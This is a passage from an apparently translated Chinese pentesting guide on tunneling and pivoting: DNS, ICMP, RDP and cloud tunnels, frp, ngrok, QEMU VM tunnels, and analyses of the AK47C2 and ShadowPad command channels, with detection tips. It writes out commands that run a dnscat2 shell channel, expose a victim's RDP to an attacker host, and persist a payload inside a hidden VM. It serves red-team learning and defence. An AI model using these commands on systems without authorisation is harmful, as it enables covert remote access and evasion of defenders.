该规则会持久保留，因此请使用 `netsh interface portproxy show v4tov4` 枚举规则，并在测试后明确将其删除。请注意，`portproxy` 只提供转发功能；主机防火墙也必须允许监听端口。<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>使用 WinDivert 进行基于源地址限制的端口伪装

获得加载数据包驱动程序所需的管理员权限后，Windows 植入程序可以让监听器继续使用较高的本地端口，同时向选定的控制端呈现一个现有服务端口。在报告所述的 WinDivert 设计中，入站筛选器同时匹配**公共 TCP 目标端口和**配置的源 IP，将目标地址改写为后门的本地监听器，并将出站源端口改写为公共服务端口。与`netsh portproxy`或通用的[PortBender 重定向](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)不同， 此筛选器会让其他源地址仍能访问合法服务所用的公共端口。<sup>[[68]](#references)</sup>

植入程序会检查重定向连接是否包含`0x11223344`；只有匹配的会话才会进入命令处理流程。它会将不匹配的会话转发到 `127.0.0.1:<external_port>` 上的真实服务，因此错误的触发条件不一定会导致服务中断。这种模式需要驱动程序、内部侦听器、源过滤、**双向**端口重写以及有效的回退路径；仅重写入站数据包无法在回复中保留预期的外部端口。<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP 和 Proxifier

你需要拥有**对系统的 RDP 访问权限**。\
下载：

SocksOverRDP 使用远程桌面动态虚拟通道，通过现有 RDP 会话传输 SOCKS5 连接；客户端插件在 `127.0.0.1:1080` 上监听，服务器组件则运行在 RDP 目标主机上。<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64 二进制文件](https://github.com/nccgroup/SocksOverRDP/releases) - 此工具使用 Windows 远程桌面服务功能中的 `Dynamic Virtual Channels`（`DVC`）。DVC 负责**通过 RDP 连接隧道传输数据包**。
2. [Proxifier 便携版二进制文件](https://www.proxifier.com/download/#win-tab)

在客户端计算机上加载 **`SocksOverRDP-Plugin.dll`**，如下所示：

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

现在我们可以通过 **RDP** 使用 **`mstsc.exe`** **连接**到 **受害者**， 并且我们应该会收到一条**提示**，说明**SocksOverRDP 插件已启用**，它将在 **127.0.0.1:1080** 上**监听**。

通过 **RDP** **连接**，然后在受害者的计算机上上传并执行 `SocksOverRDP-Server.exe` 二进制文件：

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

现在，在你的计算机（攻击者）上确认 1080 端口正在侦听：

```
netstat -antb | findstr 1080
```

现在你可以使用 [**Proxifier**](https://www.proxifier.com/) 通过该端口代理流量。<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>RDP 虚拟通道搜寻

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) 是另一种 RDP 虚拟通道隧道；其默认通道名称为 `rdp2tcp`， 不过操作人员可以选择其他名称。<sup>[[56]](#references)</sup> 通道的创建和关闭会记录在 `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` 中，事件 ID 分别为 **132** 和 **148**。搜寻 `rdp2tcp` 及罕见/随机通道名称，然后将其与预期通道进行比较，例如 `XPSRD`、`cliprdr` 和 `Microsoft::Windows::RDS::DisplayControl`。<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>代理 Windows GUI 应用程序

你可以使用 [**Proxifier**](https://www.proxifier.com/) 让 Windows GUI 应用程序通过代理访问网络。<sup>[[26]](#references)</sup>\
在 **配置文件 -> 代理服务器** 中添加 SOCKS 服务器的 IP 地址和端口。\
在 **配置文件 -> 代理规则** 中添加要代理的程序名称，以及要代理的目标 IP 连接；Proxifier 规则可以匹配应用程序、目标主机和端口。<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>通过 NTLM 代理建立隧道

前面提到的工具 **Rpivot** 可以通过使用 NTLM 身份验证的代理进行中继。**OpenVPN** 配置身份验证文件并使用 NTLMv2 方法后，也可以通过此类代理进行路由；这是穿越代理，而非绕过代理身份验证。<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm 可向上游 NTLM 代理进行身份验证、开放本地侦听端口，并将本地隧道端口映射到目标服务；客户端随后可以使用该本地端口。<sup>[[29]](#references)</sup>\
例如，转发端口 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

现在，如果你将受害者机器上的 **SSH** 服务设置为在 443 端口侦听，就可以通过攻击者机器的 2222 端口连接到它。<sup>[[29]](#references)</sup>\
你也可以使用一个 **meterpreter** 连接到 localhost:443，同时攻击者在 2222 端口侦听。<sup>[[29]](#references)</sup>

## YARP

YARP（Yet Another Reverse Proxy，另一款反向代理）是微软的 .NET 反向代理工具包。你可以在此处找到它：[https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy)。<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS 隧道

### <span class="translation-source-anchor" id="iodine"></span>碘

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine 通过 DNS 查询建立 IPv4 隧道，并使用 TUN 接口；其文档所述的配置要求两端都具备创建这些接口所需的权限。<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS 传输的开销高于直接 TCP，通常速度较慢；你可以通过此隧道建立压缩 SSH 连接，方法如下：<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**从这里下载**](https://github.com/iagox86/dnscat2)。

Dnscat2 通过 DNS 建立加密的命令与控制通道；下方的服务器和客户端命令遵循其文档说明。<sup>[[32]](#references)</sup>

如果你有的是**未加密 DNSCat 数据外传**的捕获文件，请参阅[DNSCat PCAP 解码与流恢复](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md)。该取证工作流程的前置条件与设置加密隧道不同。

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### <span class="translation-source-anchor" id="in-powershell"></span>**在 PowerShell 中**

你可以使用 [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) 在 PowerShell 中运行 dnscat2 客户端；其 README 说明了下方所示的 `Start-Dnscat2` 参数。<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**使用 dnscat 进行端口转发**

Dnscat2 的交互式 `listen` 命令可将本地监听器映射到远程主机和端口。<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>更改 proxychains 的 DNS 设置

Proxychains-ng 会挂钩动态链接的 TCP 连接，无法承载 UDP 或 ICMP；DNS 代理可以配置，因此应检查已安装的 `proxychains.conf` 和解析器辅助程序，而不要假定使用固定的公共解析器。旧版 `proxyresolv` 脚本提供了用于选择解析器的 `PROXY_DNS_SERVER`；需要解析内部名称时，请使用可从跳板机访问的解析器。<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Go 中的隧道

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>自定义 DNS TXT / HTTP JSON C2（AK47C2）

Storm-2603 行为者创建了一种**双通道 C2（“AK47C2”）**，滥用*仅*出站的 **DNS** 和 **普通 HTTP POST** 流量——这两种协议在企业网络中很少被拦截。<sup>[[2]](#references)</sup>

1. **DNS 模式（AK47DNS）**
   • 生成一个随机的 5 字符 SessionID（例如 `H4T14`）。  
   • 对于*任务请求*，在前面加上 `1`；对于*结果*，在前面加上 `2`，然后连接不同字段（标志、SessionID、计算机名称）。  
   • 每个字段都使用 ASCII 密钥 `VHBD@H` 进行**XOR 加密**，再进行十六进制编码，并以点号连接——最后以攻击者控制的域名结尾：

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • 请求使用 `DnsQuery()` 查询 **TXT**（以及备用的 **MG**）记录。  
   • 当响应超过 0xFF 字节时，后门会将数据**分片**为每片 63 字节，并插入标记：
     `s<SessionID>t<TOTAL>p<POS>`以便 C2 服务器重新排序。

2. **HTTP 模式（AK47HTTP）**
   • 构建一个 JSON 信封：
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • 整个数据块经过 XOR-`VHBD@H` → 十六进制编码 → 作为 **`POST /`** 请求正文发送，且请求头为 `Content-Type: text/plain`。
   • 回复遵循相同的编码方式，`cmd` 字段会通过 `cmd.exe /c <command> 2>&1`执行。

蓝队提示
• 留意异常的 **TXT 查询**：其首个标签是很长的十六进制字符串，并且总是以某个罕见域名结尾。  
• 固定 XOR 密钥后接 ASCII 十六进制编码很容易通过 YARA 检测：`6?56484244?484`（十六进制形式的 `VHBD@H`）。  
• 对于 HTTP，标记正文为纯十六进制且长度为偶数的 text/plain POST 请求。

{{#note}}
该通道确保每个子域标签均不超过 DNS 的 63 个八位字节限制，但符合协议规范并不意味着它具有隐蔽性；罕见域名、长十六进制标签和查询量仍然是检测信号。<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP 隧道

### <span class="translation-source-anchor" id="hans"></span>汉斯

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans 介绍了一种使用 TUN 设备和 ICMP 回显请求的 IPv4-over-ICMP 隧道；设置该隧道需要具备创建网络接口的相应权限。<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**从这里下载**](https://github.com/utoni/ptunnel-ng.git)。

ptunnel-ng 通过 ICMP 传输 TCP 连接，并使用下方所示的 `-p`、`-l`、`-r` 和 `-R` 选项，分别指定代理、本地监听器、目标主机和目标端口。<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) 是一款代理程序，可通过安全隧道将本地网络服务发布到线上；其 CLI 文档介绍了 HTTP、TCP 和文件 URL 端点，打印出的端点主机名可能因端点和账户而异。<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>安装

- 创建账户：https://ngrok.com/signup
- 客户端下载：

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>基本用法

**文档：** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/)。

_需要时，代理程序还支持身份验证和 TLS 选项。<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>隧道传输 TCP

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>通过 HTTP 暴露文件

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>嗅探 HTTP 请求

_适用于 XSS、SSRF、SSTI 等……_\
独立代理程序默认在 `http://127.0.0.1:4040` 提供 HTTP 检查界面；该界面仅用于 HTTP 流量。<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>隧道传输内部 HTTP 服务

`--host-header=rewrite` 选项会重写上游 HTTP `Host` 标头，使其与本地服务匹配。<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>ngrok.yaml 简易配置示例

此配置使用 ngrok Agent Config v2；命名隧道使用 `proto` 和 `addr`，并通过 `ngrok start` 启动。<sup>[[42]](#references)</sup>它会开启 3 条隧道：

- 2 条 TCP 隧道
- 1 条 HTTP 隧道，使用 /tmp/httpbin/ 中的静态文件进行暴露

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft 开发隧道

Microsoft Dev Tunnels 可通过 Microsoft 中继基础设施发布由 TCP 支持的本地服务。主机 CLI 会创建一条出站隧道，而 `devtunnel connect` 会在客户端重新创建托管端口；默认情况下，隧道需要身份验证，除非有意放宽访问控制。<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

这可以通过 `*.devtunnels.ms` 暴露 RDP，而无需在网络边界开放新的入站监听器。它还可以与 RDP 虚拟通道隧道（如 `rdp2tcp`）叠加使用，将 RDP 会话变成用于任意 TCP 流量的第二阶段跳板。<sup>[[58]](#references)</sup>

进行威胁狩猎时，可关联 Dev Tunnels CLI 的执行记录、与 `*.devtunnels.ms` 的 DNS/TLS 流量，以及异常的 RDP 虚拟通道事件。隧道经过身份验证，并不意味着它就是良性的，哪怕使用的是 Microsoft 所有的中继服务。<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared（Cloudflare Tunnel）

Cloudflare Tunnel 的 `cloudflared` 连接器会建立出站连接；已发布的应用可以路由 HTTP、HTTPS、TCP、SSH 和 RDP，而快速隧道则用于 HTTP 开发。<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>快速隧道单行命令

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5 源站（旧模式）

旧版 `--socks5` 标志告诉 `cloudflared` 本地源站使用 SOCKS5；它不会创建本地 SOCKS5 监听器。对于托管隧道，`originRequest.proxyType: socks` 用于配置 SOCKS5 源站处理。<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>使用 DNS 的持久隧道

本地管理的隧道配置使用如下所示的小写键 `tunnel`、`credentials-file` 和 `url`。<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

启动连接器：

```bash
cloudflared tunnel run mytunnel
```

连接器会建立出站连接，默认协商使用 QUIC，并在必要时回退到 HTTP/2；不要假定每种部署都使用 TCP/443。运行时仅使用部署所需的权限。<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP（Fast Reverse Proxy）

[`frp`](https://github.com/fatedier/frp) 是一个 Go 反向代理，支持 **TCP、UDP、HTTP/S、STCP/SUDP、TCPMUX 和 XTCP**。XTCP 使用 P2P 打洞，其成功与否取决于 NAT。从 **v0.53.0** 开始，它可以作为 **SSH 隧道网关**运行，因此目标主机无需 `frpc` 二进制文件，即可使用标准 OpenSSH 客户端。<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>经典反向 TCP 隧道

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>使用新版 SSH 网关（无需 frpc 二进制文件）

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

上述命令使用标准 OpenSSH 客户端，将受害者的端口 **8080** 映射为 **attacker_ip:9000**，同时由 `frps` 提供网关。<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>STUN 辅助的 UDP 回连

通过 UDP 套接字发送 STUN Binding 请求，可以揭示其服务器反射 IP 地址和端口；周期性流量则可维持 NAT 映射。公共 STUN 服务器不是任意控制数据包的中继。<sup>[[60]](#references)</sup>一项经过分析的回连设计会保留同一个 UDP 套接字，用于发送简短的控制数据报， 随后使用*单独的出站 TCP 连接*，在触发信号到达后获取并执行命令。<sup>[[59]](#references)</sup>

要接收控制器发送的 UDP 数据包，设计仍需将映射信息共享给控制器，并满足 NAT 的过滤策略。基于地址或端口的过滤可能接受来自 STUN 服务器的回复，却丢弃来自其他端点的数据包。<sup>[[60]](#references)[[61]](#references)</sup>经过分析的后门，其会合路径未经验证， 因此，仅凭成功收到 STUN 回复并不能证明其控制通道可达。<sup>[[59]](#references)</sup>如需了解另一种具有明确会合机制和中继回退方案的独立协议，请参阅 另请参见 [PPPP 摄像机 NAT 穿透](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport)。

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>使用 QEMU 构建隐蔽的基于虚拟机的隧道

QEMU 用户模式网络无需 root 或管理员权限即可使用虚拟网络，而 `-netdev user,hostfwd=...` 可转发 TCP、UDP、或 UNIX 连接，使其从主机到达客户机。<sup>[[51]](#references)</sup>TrustedSec 记录了一起事件：攻击者使用 Tiny Core QEMU 虚拟机，并尝试建立反向 SSH 隧道；在该事件中，面向主机的 EDR 可能无法发现客户机内部的活动。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>快速单行命令

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• 上述命令会启动一个 **Tiny Core Linux** 客户机，分配 256 MiB 客户机内存并使用 qcow2 磁盘映像；该磁盘映像并非内存盘。
• Windows 主机上的端口 **2222/tcp** 会透明转发到客户机内的 **22/tcp**。  
• 从攻击者的角度看，目标仅开放了端口 2222；所有到达该端口的数据包都由虚拟机中运行的 SSH 服务器处理。

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>通过 VBScript 隐蔽启动

TrustedSec 在上述事件中发现了由 VBS 驱动启动的 QEMU，以及 Tiny Core 映像。<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

使用 `cscript.exe //B update.vbs` 运行脚本可隐藏窗口。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>客户机内持久化

上述事件描述了如何通过 `/opt/bootlocal.sh` 和 `/opt/filetool.lst` 在无状态 Tiny Core 客户机中实现持久化：<sup>[[1]](#references)</sup>

1. 将载荷放到 `/opt/123.out`  
2. 追加到 `/opt/bootlocal.sh`：

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. 将 `home/tc` 和 `opt` 添加到 `/opt/filetool.lst`，这样关机时载荷就会被打包到 `mydata.tgz` 中。

### <span class="translation-source-anchor" id="telemetry-considerations"></span>遥测注意事项

• 主机上仍会留下 QEMU 进程、qcow2 映像以及任何主机转发的监听端口。
• 仅针对主机的进程扫描可能不会检查客户机进程，但虚拟化并不能保证规避检测；网络、QEMU 和映像遥测仍可能暴露相关活动。<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>防御建议

• 对用户可写路径中的**意外 QEMU/VirtualBox/KVM 二进制文件**发出警报。  
• 阻止由 `qemu-system*.exe` 发起的出站连接。  
• 搜索罕见的监听端口（2222、10022 等），尤其是紧随 QEMU 启动后开始监听的端口。

## <span class="translation-source-anchor" id="iishttpsys-relay-nodes-via-httpaddurl-shadowpad"></span>通过 `HttpAddUrl` 建立 IIS/HTTP.sys 中继节点（ShadowPad）

Check Point 指出，ShadowPad 的 IIS 模块会通过 `HttpAddUrl` 绑定 URL 前缀，将遭入侵的边界 Web 服务器变成后门和中继节点。<sup>[[3]](#references)</sup>

同一份报告还详细介绍了默认值、通配符监听器、数据包解密、中继队列和调试遥测，概要如下。<sup>[[3]](#references)</sup>

* **配置默认值** – 如果模块的 JSON 配置未提供某些值，则会回退到看似合理的 IIS 默认值（`Server: Microsoft-IIS/10.0`、`DocumentRoot: C:\inetpub\wwwroot`、`ErrorPage: C:\inetpub\custerr\en-US\404.htm`）。这样，IIS 就会以正确的品牌信息响应正常流量。
* **通配符拦截** – 操作者提供以分号分隔的 URL 前缀列表（主机名和路径中可使用通配符）。模块会对每个条目调用 `HttpAddUrl`，使 HTTP.sys 将匹配的请求路由到恶意处理程序；不匹配的请求则回退到 IIS 的正常处理流程。
* **加密的首个数据包** – 请求正文的前两个字节携带自定义 32 位伪随机数生成器（PRNG）的种子。在协议解析之前，后续每个字节都会与生成的密钥流进行异或运算：

  ```python
  def decrypt_first_packet(buf):
      seed = buf[0] | (buf[1] << 8)
      num = seed & 0xFFFFFFFF
      out = bytearray(buf)
      for i in range(2, len(out)):
          hi = (num >> 16) & 0xFFFF
          num = (hi * 0x7093915D - num * 0x6EA30000 + 0x06B0F0E3) & 0xFFFFFFFF
          out[i] ^= num & 0xFF
      return out
  ```

* **中继编排** – 该模块维护两个列表：“服务器”（上游节点）和“客户端”（下游植入程序）。如果约 30 秒内未收到心跳信号，就会清除相应条目。当两个列表都不为空时，它会将第一个正常运行的服务器与第一个正常运行的客户端配对，并在两者的套接字之间直接转发字节，直到其中一端关闭连接。
* **调试遥测** – 可选日志会记录每对连接的源 IP、目标 IP 和转发字节总数。调查人员利用这些线索重建了横跨多个受害者的 ShadowPad 网状网络。

---

## <span class="translation-source-anchor" id="other-tools-to-check"></span>其他可查阅的工具

- [https://github.com/securesocketfunneling/ssf](https://github.com/securesocketfunneling/ssf)
- [https://github.com/z3APA3A/3proxy](https://github.com/z3APA3A/3proxy)

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [藏身于暗影：通过 QEMU 虚拟化建立隐蔽隧道](https://trustedsec.com/blog/hiding-in-the-shadows-covert-tunnels-via-qemu-virtualization)
- [2] [Check Point Research – ToolShell 之前：探究 Storm-2603 以往的勒索软件行动](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [3] [Check Point Research – 深入 Ink Dragon：揭示隐蔽攻击行动的中继网络与内部运作](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Evil-WinRM 自述文件](https://raw.githubusercontent.com/Hackplayers/evil-winrm/master/README.md)
- [5] [Nmap 参考指南：绕过防火墙/IDS 限制](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [OpenBSD ssh 手册](https://man.openbsd.org/ssh)
- [7] [OpenBSD sshd_config 手册](https://man.openbsd.org/sshd_config)
- [8] [OpenSSH 9.6 发行说明](https://www.openssh.org/txt/release-9.6)
- [9] [sshuttle 自述文件](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit：在 Metasploit 中进行枢转](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Metasploit socks_proxy 模块文档](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Metasploit autoroute 模块文档](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike：SOCKS 代理](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike：反向端口转发](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [reGeorg 自述文件](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [Chisel 自述文件](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Ligolo-ng 快速入门](https://docs.ligolo.ng/Quickstart/)
- [18] [Ligolo-ng 监听器](https://docs.ligolo.ng/Listeners/)
- [19] [Ligolo-ng 本地主机](https://docs.ligolo.ng/Localhost/)
- [20] [rpivot 自述文件](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [socat 手册](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [PuTTY Plink 手册](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [PuTTY 命令行选项](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [Microsoft netsh interface portproxy 命令](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [SocksOverRDP 自述文件](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [Proxifier 文档](https://www.proxifier.com/docs/win-v4/)
- [27] [Proxifier 代理规则](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [OpenVPN 2.7 手册](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [YARP 自述文件](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [iodine 自述文件](https://code.kryo.se/iodine/README.html)
- [32] [dnscat2 自述文件](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [dnscat2-powershell 自述文件](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [proxychains-ng 自述文件](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035：域名——实现与规范](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [ptunnel-ng 自述文件](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [ngrok Agent 命令行界面](https://ngrok.com/docs/agent/cli)
- [40] [ngrok Web 检查界面](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [ngrok 虚拟主机](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [ngrok Agent 配置 v2](https://ngrok.com/docs/agent/config/v2)
- [43] [Cloudflare Tunnel 概览](https://developers.cloudflare.com/tunnel/)
- [44] [Cloudflare Tunnel 源站参数](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Cloudflare Tunnel 设置](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Cloudflare Tunnel 配置文件](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Cloudflare Tunnel 运行参数](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [frp 概念](https://gofrp.org/en/docs/concepts/)
- [49] [frp XTCP](https://gofrp.org/en/docs/features/xtcp/)
